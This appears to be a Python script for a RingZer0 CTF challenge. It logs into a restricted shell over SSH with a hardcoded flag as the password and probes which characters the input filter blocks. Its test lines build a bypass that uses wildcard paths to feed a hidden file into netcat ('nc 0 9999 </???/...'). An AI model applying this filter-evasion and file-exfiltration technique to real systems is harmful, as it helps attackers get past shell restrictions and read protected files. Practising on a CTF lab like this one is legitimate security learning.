#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.04)
    return "".join(chunks)


def run(line):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=160, height=50)
    read_some(chan, 2.0)
    chan.send(line + "\n")
    out = read_some(chan, 1.7)
    chan.close()
    client.close()
    return "Restricted characters" in out, out.replace("\r", "").replace("\n", "|")


def main():
    tests = [
        "nc",
        "nc 0 9999",
        ": <",
        ": /",
        ": ?",
        ": 9",
        ": 0",
        "</???/??????/????????",
        "nc 0 9999",
        "nc 0 9999 </???/??????/????????",
    ]
    for line in tests:
        blocked, out = run(line)
        print(f"LINE={line!r} BLOCKED={blocked} OUT={out[:260]}")


if __name__ == "__main__":
    main()
